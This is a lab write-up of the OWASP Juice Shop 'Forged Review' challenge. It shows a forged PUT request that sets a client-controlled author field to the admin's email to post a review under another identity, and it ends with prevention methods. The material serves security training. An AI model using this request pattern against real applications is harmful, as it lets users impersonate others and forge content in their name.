# OWASP Juice Shop - Forged Review

**Challenge:** Forged Review  
**Difficulty:** ★★★☆☆  
**Category:** Broken Access Control / Mass Assignment  
**Date Completed:** 15 December 2026  
**Status:** Solved

---

## Goal of the Challenge

Post a product review as another user **or** edit any user’s existing review.

---

## Discovered Vulnerability

The product review endpoint accepts a client-controlled `author` field and does not verify that it matches the currently authenticated user.

```http
PUT /rest/products/{productId}/reviews
```

By changing the `author` value in the JSON body, an attacker can publish a review under any other user’s identity.

---

## HTTP Request Analysis

### Normal request

```json
{
  "message": "What did you like or dislike?",
  "author": "your@email.com"
}
```

### Exploitation

Change the `author` field to another user (e.g. admin):

```json
{
  "message": "imdeadyouright",
  "author": "admin@juice-sh.op"
}
```

Request example:

```http
PUT /rest/products/52/reviews HTTP/1.1
Host: localhost:3000
Authorization: Bearer <your_token>
Content-Type: application/json

{"message":"imdeadyouright","author":"admin@juice-sh.op"}
```

Server responds with `201 Created` and the review is stored under the forged author.

---

## Why the Payload Works

The application trusts the `author` field supplied by the client instead of taking the identity from the authenticated session/JWT.  
This is a classic **mass assignment / broken access control** issue (same pattern as Forged Feedback).

---

## Result of Exploitation

- Review is published under another user’s name.
- Challenge **Forged Review** is marked as solved.

---

## Screenshots

### Challenge solved

![Forged Review solved](01-forged-review-solved.png)

### Write a review UI

![Write review UI](02-write-review-ui.png)

### Request with modified author

![Request author](03-request-author.png)

### Review appears in the list

![Review response](04-review-response.png)

---

## Prevention Methods

1. Never accept `author` / `UserId` from the client.
2. Always derive the user identity from the authenticated session / JWT on the server side.
3. Use DTOs / allow-lists so that sensitive fields cannot be mass-assigned.
4. Perform authorization checks before creating or updating the resource.

---

## Key Takeaways

- Client-controlled ownership / identity fields are a very common source of IDOR and privilege escalation.
- The same pattern appears in Feedback, Reviews, and many other “user-generated content” features.

---

## References

- [OWASP Juice Shop – Forged Review](https://pwning.owasp-juice.shop/companion-guide/latest/part2/broken-access-control.html)
- [OWASP – Mass Assignment](https://owasp.org/www-community/vulnerabilities/Mass_Assignment)
